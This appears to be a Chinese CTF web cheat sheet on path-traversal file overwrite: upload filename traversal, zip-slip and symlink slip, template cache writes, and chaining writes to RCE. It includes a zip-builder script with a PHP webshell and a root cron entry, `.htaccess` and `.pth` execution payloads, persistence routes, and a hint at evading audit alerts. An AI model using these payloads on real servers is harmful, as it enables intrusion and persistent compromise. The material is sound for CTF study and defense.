---
title: "CTF Web - 相对路径覆写：上传、解压与模板渲染中的路径拼接"
categories: ["web"]
topics:
  - "上传落盘的路径拼接与 ../ 归一化时机"
  - "zip/tar 解压的 zip-slip 与软链接穿越"
  - "模板/日志/缓存的相对路径写入点"
  - "从任意写文件到 RCE 的落点选择"
signals:
  - "上传接口的 filename 或 path 参数被直接拼进保存路径，响应回显保存后的相对路径"
  - "存在解压功能，且上传的 zip 里有 ../ 或绝对路径条目时返回成功"
  - "应用用 file_put_contents/写入模板缓存，模板目录在 web 根下可访问"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - 相对路径覆写：上传、解压与模板渲染中的路径拼接

> **适用版本**：PHP 5.6–8.3、Python 3.6+、Java 8–21、Node 14+ 的常见 Web 框架与解压库
> **最后更新**：2026-12-10
> **覆盖**：路径拼接语义、`..` 归一化时机、zip-slip 与软链接条目、解压后落点选择、模板编译缓存写入、覆盖与链接跟随、任意写文件到 RCE 的链式利用
> **参考**：ZIP 应用笔记 APPNOTE、POSIX 路径名解析规范、Python zipfile 与 tarfile 标准库文档、PHP 文件系统函数手册、Twig 模板引擎文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先判断这是"新增文件"还是"覆盖已有文件"，两条路线的落点清单完全不同。
再看 `..` 是**保存前**归一化还是**读取时**归一化，这决定 `../` 是真写出去还是只在后续读取时越界。
最后确认写盘进程身份与挂载状态：root 与非 root 的可用落点差一个数量级，overlay 只读层会让写入静默失败。
还要确认"写"与"读"不是同一个目录：应用写在 A 目录、包含点读的是 B 目录时，穿越深度要按 B 来算。

- 看到上传响应回显 `uploads/xxx.jpg` 这类相对路径：说明服务端用自己的策略拼装路径，下一步把 multipart 的 `filename` 改成 `../../static/x.php` 试 `..` 过滤强度。
- 看到解压接口对含 `../` 条目的 zip 返回成功：说明解压库未校验条目名，下一步构造软链接条目与绝对路径条目探边界。
- 看到应用把内容写进 `templates/`、`var/cache/`、`static/`：说明存在"写模板即执行"的机会，下一步确认该目录是否在 web 根下可直接请求。
- 看到错误信息泄漏拼接后的完整路径：说明拼接点就在附近，下一步直接用绝对路径参数覆盖前缀，比猜相对深度更快。
- 看到 `file_put_contents`、`Files.write`、`open(..., 'w')` 出现在写缓存/写配置的代码路径：说明覆写语义成立，下一步找已被 include 或已被反序列化的既有文件。
- 看到写入进程以 `www-data` 运行且目标目录属主是 root：说明大多数系统落点不可用，下一步转向应用自身的模板、缓存、上传目录。
- 看到解压后统一 `chmod` 或 `chown`：说明落点马上可变可执行，下一步优先选钩子、`bin/` 与配置目录。
- 看到用户输入被当成模板名或缓存键：说明写入路径可由逻辑名推导，下一步直接算编译缓存文件名。
- 看到报错里出现 `realpath` / `commonpath`：说明校验确实存在，下一步核对它校验的 base 与写入用的 base 是否同一个。
- 看到上传 zip 后目录里出现新软链接：说明解压器还原了链接条目，下一步用链接做二次写入。
- 看到框架把 session 写成文件且路径可控：说明 session 目录也是落点，下一步把 payload 写进 session 再配合包含。

## 核心知识点

六个知识点按"拼接 → 解压 → 落点 → 模板 → 覆盖 → 链"排列，前两个决定能不能写出去，中间两个决定写哪里，最后两个决定怎么变成执行。
每个落点都要同时回答三个问题：目录属主是谁、写进去的文件会不会被解析、多久被触发一次。

### 1. 路径拼接：绝对路径覆盖与归一化时机

拼接函数自身不做越界校验，它只做字符串合并，"写到了 base 之外"是合并后的正常结果。

- `os.path.join(base, name)` 在 POSIX 下遇到以 `/` 开头的第二参数会**丢弃**整个 base；`pathlib` 的 `Path(base) / name` 语义相同，`Path('uploads') / '/etc/passwd'` 直接得到 `/etc/passwd`。
- Windows 下 `\` 与 `/` 都是分隔符，`..\..\x` 与 `../../x` 等价；`C:foo` 是盘符相对路径，会保留盘符并重置路径；`\\?\` 前缀走长路径解析，绕过 `MAX_PATH` 与部分字符串过滤。
- 归一化时机决定成败：`os.path.normpath` / `Path.resolve()` 若在保存前执行，`../../etc/x` 会真的落到 `/etc/x`；若在读取时才执行，写入被限制在 base 内，但后续 `include`/`open` 仍可越界。
- 常见"防护"都是单次替换：`str_replace('../', '', $p)` 处理后 `....//` 剩 `../`，`..%2f` 在未解码时根本匹配不到。
- PHP `basename()` 在 Linux 只认 `/`，Windows 版把 `\` 也当分隔符，同一份代码两端行为不同；`..%5c`、`..\/` 必须配合一次 `urldecode` 才成形。
- `..;/` 依赖中间件的路径参数解析：Tomcat 会把 `;` 之后当矩阵参数截断，Spring 拼接时把 `..;/` 当普通段，两者归一化结果不一致就产生穿越。
- 双重编码 `%252e%252e%252f` 命中"解码一次后校验、解码两次后使用"的顺序缺陷；`%c0%af` 这类 overlong UTF-8 针对不同解码器。
- `md5(name)+ext` 式的重命名看似安全，但 `ext` 常取自用户文件名，`x.php` 或 `x.php%00.jpg` 在老版本上仍能改写扩展名。
- 校验要比较 `os.path.realpath(target)` 与 `os.path.realpath(base)` 的关系，用 `os.path.commonpath` 而不是字符串 `startswith`，否则 `/var/www/../www2` 这类兄弟目录会误判放行。
- 修复范式是先拼、再 realpath、再取相对路径判断是否以 `..` 开头，并且拒绝软链接分量，而不是在黑名单里逐个删字符。
- `os.path.abspath` 按当前工作目录解析相对路径，cwd 不同结果不同，复现时要用目标进程的 cwd 而不是 shell 的。
- 反斜杠在 POSIX 下只是普通字符，`..\..\x` 在 Linux 上不穿越；但若后续被 Windows 组件或 `ntpath` 处理就会穿越，混部环境两头都要测。
- `shutil.copy`、`Files.copy` 不改变拼接语义，只是把拼接结果当成最终路径，覆盖判定仍按前一条走。
- 拼接结果若进日志、进 SQL、进模板，还会叠加二次注入面，别只盯着文件系统。
- 过滤器只拦 `../` 却不拦 `..%5c`、`....//` 时，先枚举它的归一化函数（`normpath`、`realpath`、`PathUnescape`），再针对性构造。

### 2. 解压：条目名、软链接与库的默认行为

解压的本质是"用压缩包里的名字在当前目录 create 文件"，而名字由攻击者完全控制。

- ZIP 条目名可以是 `../../etc/cron.d/x`、`/etc/cron.d/x`、`C:\x`；解析器与写盘器对"名字是否合法"的判断经常不一致。
- 符号链接条目藏在 `external_attr` 的高 16 位，`0xA1FF` 表示 `S_IFLNK|0777`，条目内容就是链接目标；解压器还原软链接后，后续同名写入会跟随到链接目标。
- 软链接穿越（symlink slip）不出现任何 `..`：先解出 `link -> /`，再解出 `link/etc/cron.d/x`，两步都干净，黑名单拦不住。
- tar 更直接：条目类型 `1` 是硬链接、`2` 是软链接，硬链接条目可以指向 `/etc/passwd`；`tar --absolute-names` 造出的条目自带绝对路径。
- Python `tarfile.extractall` 长期不校验成员名，官方文档把"过滤成员"的责任交给调用方。
- `zipfile.ZipFile.extract` 在 3.6+ 会 `splitdrive` 并丢弃 `..`/`.` 分量，但依赖 `os.path.commonprefix` 做前缀比较的实现存在 `/tmp/a` 与 `/tmp/ab` 误判；一旦代码自己拼路径或解压后按清单二次搬移，这层保护即失效。
- Java `ZipInputStream.getNextEntry().getName()` 原样返回，`new File(dir, name)` 直接穿越；`entry.getName().contains("..")` 挡不住绝对路径条目。
- Node 的 `unzipper`、老版 `adm-zip`、Go 的 `archive/zip` 行为各异，判据是解压后有没有做 `filepath.Clean` 加前缀比较。
- 条目名编码也是攻击面：缺失 UTF-8 标志时按 CP437 解码，校验看到的名字与落盘用的名字可能不是同一个。
- 只限制条目数量与解压体积是防炸弹，不防穿越；两件事要分开做。
- 条目名校验要在**解码后**做：UTF-8/CP437、`%2e`、`\u002e` 都先统一成字节再判断，否则永远是"看着干净、落盘名脏"。
- 白名单比黑名单可靠：只允许字母数字与 `._-`，并拒绝以点开头的分量，`..` 自然进不来。
- 有些实现先 `realpath` 校验、再 `mkdir -p` 父目录，`mkdir` 那一步用的还是原始路径，照样能写出去。
- 空条目名或 `./` 条目在部分库里被当成当前目录，随后的 `chmod`/`chown` 会打偏到解压根。
- Info-ZIP 的 `unzip` 对含 `..` 的条目会告警并改写，多数语言库不会；判据是目标用的是命令行还是库。

### 3. 落点：写到哪里才有执行语义

同样是任意写，"写哪里"决定链的长度，按"写入即执行"到"需要等待触发"排序。

- `templates/`、`views/`、`theme/`：模板引擎按名字加载，写入即渲染，配合模板注入可直接执行。
- `static/`、`public/`、`uploads/`：只提供静态服务，需配合解析配置（`.htaccess`、`php.ini`、`.user.ini`）或客户端漏洞。
- `.git/hooks/pre-commit`、`post-checkout`：需要文件有可执行位、命名命中钩子名，且 `core.hooksPath` 未被改写。
- `/etc/cron.d/x`、`/var/spool/cron/crontabs/root`：`cron.d` 要求 `分 时 日 月 周 用户 命令` 六段，文件名不能含 `.`（run-parts 命名限制），且不能 group/world 可写。
- `~/.ssh/authorized_keys`：`StrictModes` 会校验家目录与文件权限，`700`/`600` 才生效；`~/.ssh/config` 里的 `ProxyCommand` 在本地 ssh 时执行。
- `site-packages/x.pth`：`site` 模块启动时逐行处理，以 `import ` 开头的行会被 `exec`，是"下次起 Python 就执行"的稳定落点。
- `conf.d/*.conf`：`IncludeOptional` 让新增文件即可被加载，但需要 reload 才生效。
- `logs/`、`cache/`、`sessions/`：本身不可执行，靠包含漏洞把日志当代码，关键是文件内容能否被完整控制。
- `conftest.py`、`node_modules/.bin/*`、`bin/*`：分别命中 pytest 收集、npm 脚本执行、PATH 查找。
- `php.ini`、`.user.ini`：`auto_prepend_file` 让每次请求先执行指定文件，不需要动 `.htaccess`。
- 覆盖类落点要先把原文件读出来，保住语法再追加，否则服务直接挂掉、链断在最后一步。
- `~/.local/lib/python3.x/site-packages` 与 `/usr/lib/python3/dist-packages` 都是 `.pth` 候选，先用 `python -c 'import site; print(site.getsitepackages())'` 确认实际搜索路径。
- `/etc/ld.so.preload` 与 `/etc/ld.so.conf.d/*.conf` 写对格式即在下一次动态链接时生效，需要 root 且不能写坏格式。
- `~/.bashrc`、`/etc/profile.d/*.sh`：等一次交互式登录，比 cron 更容易命中运维习惯。
- `wp-config.php`、`config.php`、`.env`：改写配置拿数据库口令或打开 debug，属于"写配置"而非"写代码"。
- `wp-content/plugins/`、`modules/`、`extensions/`：插件目录常被自动加载，写进去等价于装了个插件。

### 4. 模板与渲染：编译缓存就是可写的代码

模板引擎把模板编译成 PHP/Python 缓存文件落盘，而缓存目录经常就在 web 根下。

- Twig 3 的编译文件名来自模板逻辑名的 `sha256`，目录取哈希前两位再取两位（`var/cache/dev/twig/ab/cd<hash>.php`），知道逻辑名与版本就能算出精确落点。
- Twig 2 用 `hash('sha256', $name)` 生成后缀，路径同样可预测；`debug` 环境缓存长期有效，写完即被加载。
- Smarty 的 `templates_c/` 默认在站点目录，编译名同样由模板名派生，`compile_check` 关闭时旧缓存不会重建。
- Jinja2 的 `FileSystemLoader` 用 `split_template_path` 拒绝 `..`，但自定义 loader、`render_template_string`、"模板名取自用户输入"三件事组合起来就是 SSTI。
- Thymeleaf 的 `file:` 前缀（`spring.thymeleaf.prefix=file:./templates/`）会把模板解析落到本地文件系统，`__${...}__` 预处理还能做表达式注入。
- 模板注入只能读到受限对象、无法直接写盘时，退回"写编译缓存"：先让渲染结果包含目标内容，再请求缓存 URL 触发。
- 判断缓存是否可访问：直接请求编译后的相对路径，返回 200 且内容是未解析的模板源码，说明目录可读但不在执行上下文。
- 模板目录可写加模板名可控，等于不需要 RCE 原语：写一个含执行语句的模板，再让应用正常渲染它。
- OPcache 的 `validate_timestamps=0` 会让新写文件不被立即加载，需要触发 reload 或换一个未被缓存的文件名。
- 编译缓存被 `cache:clear` 清理时，链会断；落点优先选不参与清理的目录。
- 编译缓存目录的属主常是 `www-data`、与上传目录同级，是最容易得手的落点，先看权限再算文件名。
- 缓存键里含环境名（`dev`/`prod`），路径差一个目录就 404，先用报错页确认当前环境。
- `prod` 下模板改动要 `cache:clear` 才生效，此时覆盖"未被缓存的模板"比新增缓存文件更快。
- 模板继承会额外生成父模板缓存，写子模板时注意父模板可能被优先命中。

### 5. 覆盖而非新增：截断、追加与链接跟随

覆盖的目标是"已存在且会被执行或被读取"的文件，新增的目标是"约定位置"，两者失败模式不同。

- `w`/`wb` 模式先截断再写，原内容全丢；`a` 模式追加，适合往配置、`authorized_keys`、日志尾部塞内容而不破坏已有语法。
- `open(path, 'w')` 与 PHP `file_put_contents` 都跟随软链接写到链接目标，防跟随要 `O_NOFOLLOW`，脚本层默认没有。
- 先写 `ln -s /etc/passwd x` 再让应用写 `x`，写入方以为在写普通文件，实际改写的是链接目标。
- 硬链接不能跨文件系统、不能指向目录，"硬链接加覆盖"只在同一挂载点内成立。
- 容器里 `/` 常是 overlay 只读层，可写的是 upper 层与 tmpfs；写 `/etc/` 看似成功但容器重启即回滚，等不到 cron 触发。
- `/proc`、`/sys`、`/dev` 多数只读或语义特殊，`/proc/self/mem` 一类需要额外条件，不要当默认落点。
- 覆盖系统文件要保住语法：改 `/etc/passwd` 必须维持 `user:x:uid:gid::/home:/bin/sh` 的冒号分段，否则登录链直接断。
- `tmp + rename` 的原子写会改变最终落点与权限位，并可能绕过对被覆盖文件本身的监控。
- 权限继承受 umask 影响，`0644` 的文件不会被 cron 或 shell 执行，需要显式 `chmod +x`，而多数写入原语不带 chmod。
- 判断是否真写进去：看 `stat` 的大小与 mtime 变化、看错误日志，不要只看 HTTP 200。
- `file_put_contents` 的 `FILE_APPEND|LOCK_EX` 适合并发追加日志，不会互相截断。
- SELinux/AppArmor 会在权限之外再拦一层，`ls -Z` 看上下文，写成功却读不到时常是它。
- 覆盖 `/etc/cron.d/` 既有文件要保留末尾换行，cron 会忽略没有换行结尾的最后一行。
- `authorized_keys` 一律追加不覆盖，覆盖会把原有公钥清空，等于断了正常运维入口。
- 覆盖前先把原文件备份到可读位置，链断了还能回滚，也避免把目标服务打挂。

### 6. 利用链：从写文件到执行

写文件本身不是漏洞，把"写"接到"执行"上才算完成利用，下面每条都是成熟组合。

- `.htaccess` 路线：写 `AddType application/x-httpd-php .jpg` 到 `uploads/.htaccess`，再传图片马，请求 `.jpg` 即执行；前提是 `AllowOverride All` 且跑 Apache 而非 nginx。
- `php.ini`/`.user.ini` 路线：设 `auto_prepend_file=/var/www/html/uploads/x.jpg`，无需改 `.htaccess`，对 PHP-FPM 生效。
- crontab 路线：写 `/etc/cron.d/x`（六段格式、文件名无点号），等一分钟；容器里 cron 常未启动，先确认进程再等。
- ssh 路线：写 `~/.ssh/authorized_keys` 并修好 `600`，直接带私钥登录；`StrictModes no` 时权限可放宽。
- Python 路线：写 `site-packages/zz.pth`，内容为一行 `import os; os.system('id')`，等下一个 Python 进程启动。
- 测试与构建路线：写 `conftest.py` 让 pytest 收集时执行，写 `node_modules/.bin/x` 让 npm script 命中，写 `bin/` 下同名脚本劫持 PATH。
- 模板路线：直接覆盖模板文件，或在模板目录新增可被路由访问的文件，请求即渲染。
- 组合拳：先写 `.htaccess` 拿 webshell，再用 webshell 写 cron 或 ssh 做持久化，避免只有一次性入口。
- 钩子与脚本落点需要可执行位，写入原语不能 `chmod` 时，改为覆盖**已经可执行**的既有脚本。
- `ld.so.preload` 路线：先落一个共享库，再在 `/etc/ld.so.preload` 写它的路径，下一次任意动态链接程序启动即加载。
- `systemd` 的 `.service`/`.timer` 写到 `/etc/systemd/system/`，需要 `systemctl daemon-reload`，物理机比容器常见。
- webshell 落地后先 `id`、`uname -a`、`ls /`，确认容器边界再决定走 cron 还是 ssh。

```apache
AddType application/x-httpd-php .jpg
php_value auto_prepend_file /var/www/html/uploads/x.jpg
```

## 攻击链与解题流程

五步的顺序不能乱：前两步只确认"能不能写、写到哪"，后三步才考虑"写什么、怎么执行"。
每一步都留一个可观测的回执（回显路径、状态码、文件属性），比凭感觉继续加深 `../` 更省时间。

### Step 1：确认拼接点与可控参数
**目的**：定位哪个参数最终进入保存路径，以及校验发生在拼接前还是拼接后。
**命令**：`curl -F 'file=@a.jpg;filename=../../probe.txt' T:8000/upload`
**失败分支**：回显仍是 `probe.txt` 说明服务端取了 `basename`，改试 `..%2f`、`....//`、`..;/` 与绝对路径 `C:\`、`/tmp/`。

### Step 2：判断归一化时机与工作目录
**目的**：确认 `../` 是写到 base 之外，还是只在后续读取时越界。
**命令**：`curl -F 'file=@a.jpg;filename=../../../../tmp/x.txt' T:8000/upload`，再请求 `/tmp/x.txt` 对应的静态路由比对。
**失败分支**：写不进去看错误码与日志里的绝对路径，改按"读取时归一化"思路找包含点，而不是继续加深 `../`。

### Step 3：选定落点并构造载荷
**目的**：在"写入即执行"的落点里挑一个当前权限够得着的。
**命令**：`curl -F 'file=@s.php;filename=../templates/x.php' T:8000/upload`
**失败分支**：目录不可写就换 `site-packages`、`cron.d`、`.ssh`；全不可写时退回覆盖既有模板或缓存文件。

### Step 4：触发执行
**目的**：让落点文件被解析、被 include 或被加载。
**命令**：`curl T:8000/templates/x.php`，或等待 cron 分钟边界、next Python 进程启动。
**失败分支**：返回源码说明目录不在执行上下文，改 `.htaccess` 或 `auto_prepend_file`；返回 404 说明路径算错，用 `stat` 反推。

### Step 5：验证与持久化
**目的**：确认命令真实执行，并从一次性入口升级为稳定入口。
**命令**：`curl 'T:8000/templates/x.php?0=id'`
**失败分支**：命令无回显说明函数被禁用，改 `file_get_contents` 或写文件回读；无网络回连时用 DNS 或时间盲注确认。

拿到第一个入口后不要停在原地：把同样的写入原语再打一次到另一个落点，单点被判掉时还有第二条路。

## 常见变体与绕过

- **双写穿越**：`....//` 在单次删除 `../` 后重新拼成 `../`；判据是过滤代码只替换一次而未循环。
- **编码态穿越**：`..%2f`、`%252e%252e%252f` 命中解码次数不一致；判据是 WAF 解码层与应用解码层不同步。
- **分号矩阵**：`..;/` 依赖中间件把 `;` 后当矩阵参数截断；判据是目标为 Tomcat/Spring 且做了字面量 `..` 拦截。
- **绝对路径覆盖**：第二参数以 `/` 或 `C:\` 开头直接丢弃前缀；判据是拼接用的是 `os.path.join` 或裸字符串相加。
- **软链接 slip**：先解出 `link -> /` 再解出 `link/etc/x`，全程无 `..`；判据是解压器还原 symlink 条目。
- **大小写与保留名**：Windows 不区分大小写，`web.CONFIG` 可覆盖 `Web.config`；判据是目标系统为 Windows。
- **空字节截断**：`x.php%00.jpg` 在老 PHP 与老 Java 上截断扩展名；判据是运行版本落在受影响区间。
- **硬链接与目录**：tar 类型 `1` 的条目指向 `/etc/passwd`；判据是解压器未拒绝链接类条目。

## 工具与脚本模板

- 上传侧：
    - `curl -F 'file=@s.jpg;filename=../../static/x.php' T:8000/upload`：直接控制 multipart 的 filename，绕过前端改名逻辑。
    - `curl -F 'file=@s.jpg;filename=..%2f..%2fstatic%2fx.php' T:8000/upload`：测试服务端是否二次解码。
    - Burp 拦截 multipart：把 `filename="a.jpg"` 改成 `filename="../templates/a.php"`，保留原始 `Content-Type` 不动。
- 压缩包构造：
    - `python3 mkzip.py`：用 `zipfile.ZipInfo` 自定义条目名与 `external_attr`，同时产出软链接条目。
    - `tar --absolute-names -cf evil.tar /etc/cron.d/pwn`：造带绝对路径条目的 tar。
    - `python3 -c "import tarfile;t=tarfile.open('e.tar','w');i=tarfile.TarInfo('/etc/x');t.addfile(i)"`：造硬链接或绝对路径条目。
- 落点探测：
    - `find / -name '*.pth' -writable 2>/dev/null`：找可写的 Python 启动注入点。
    - `ls -la /var/www/html/`：先看目标是软链接还是普通文件，再决定覆盖方式。
    - `ps aux | grep -E 'cron|supervisor|python'`：确认等待触发的进程是否存在。
- 验证侧：
    - `inotifywait -m -r /var/www/html`：观察写入是否发生、是否被 `tmp + rename` 覆盖。
    - `php -r 'var_dump(file_get_contents("/tmp/x"));'`：确认落地内容完整未被截断。
    - `stat -c '%n %s %Y %a' /tmp/x`：确认大小、mtime 与权限位符合预期。

```python
import zipfile
z = zipfile.ZipFile('evil.zip', 'w')
z.writestr('../../var/www/html/s.php', '<?php system($_GET[0]); ?>')
info = zipfile.ZipInfo('link')
info.external_attr = (0xA1FF << 16)
z.writestr(info, '/')
z.writestr('link/etc/cron.d/pwn', '* * * * * root id > /tmp/pwn\n')
z.close()
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 回显路径只有文件名 | 服务端在拼接前取了 `basename` | 改用编码、反斜杠、`..;/` 等形态打回 |
| 上传成功但目录里没有文件 | 路径落到只读层或其它用户家目录 | 用错误回显与日志确认最终绝对路径 |
| 解压报 invalid filename | 解压库做了条目名过滤 | 改软链接条目，或先解链接再写链接下路径 |
| 写了 `.htaccess` 但图片马不执行 | `AllowOverride None` 或跑在 nginx | 换 `.user.ini`、`auto_prepend_file` 或模板落点 |
| 写入 crontab 后无回连 | cron 未运行、文件名含点号、权限过宽 | 先 `ps` 确认 cron，再改 `/etc/cron.d/` 命名与权限 |
| 覆盖 `/etc/passwd` 后无法登录 | 冒号字段写坏或缺行尾换行 | 先读原文件，按原有格式追加一行 |

- 验证：覆盖前 `readlink -f` 确认目标不是软链接，避免写到意料之外的位置。
- 验证：写入后比对 `stat` 的大小与 mtime，确认不是返回 200 但实际未落盘。
- 验证：请求目标 URL 看返回的是执行结果还是源码，决定是否需要补 `.htaccess`。
- 验证：在容器里重启一次服务或容器，确认落点不在会被回滚的只读层。
- 验证：把入口 URL 从另一个路径再访问一次（大小写、加 `./`、加 `;`），确认路由没有做二次归一化。

## 进阶方向

- Windows 目标的 `ntpath` 与 `posixpath` 混用边界：`C:foo`、`\\?\`、UNC 路径各自如何影响拼接结果。
- 条目名编码差异（UTF-8 标志位缺失时按 CP437 解码）如何让校验与落盘看到两个不同的名字。
- OPcache 与 `validate_timestamps=0` 下，如何让新写入的模板文件立即生效。
- 只读根文件系统中哪些挂载点实际可写：`/dev/shm`、`/tmp`、`/var/tmp` 的差异与持久性。
- 从"任意写"提升到"任意读"：写 `.htaccess` 加 `php_value auto_prepend_file`，或写软链接指向敏感文件。
- 防御侧如何正确实现：`commonpath` 前缀比较加 `O_NOFOLLOW`，解压白名单加条目类型拒绝。
- Kubernetes 场景下 initContainer 脚本目录、ConfigMap 挂载点的可写性差异。
- 反向思考：如果目标把解压放到独立进程且以 root 跑，如何在不触发审计告警的前提下验证写入成功。

## 参考来源

- ZIP 应用笔记 APPNOTE（PKWARE，条目结构与 external attributes 一节）
- POSIX 路径名解析规范（IEEE Std 1003.1，路径名解析与点段处理）
- Python 标准库 zipfile 与 tarfile 文档（extract 成员过滤与安全说明）
- PHP 文件系统函数手册（`file_put_contents`、`basename`、`move_uploaded_file`）
- Twig 模板引擎文档（编译缓存命名与 `cache` 目录布局）
- OpenSSH `sshd_config` 手册（`StrictModes`、`AuthorizedKeysFile`）
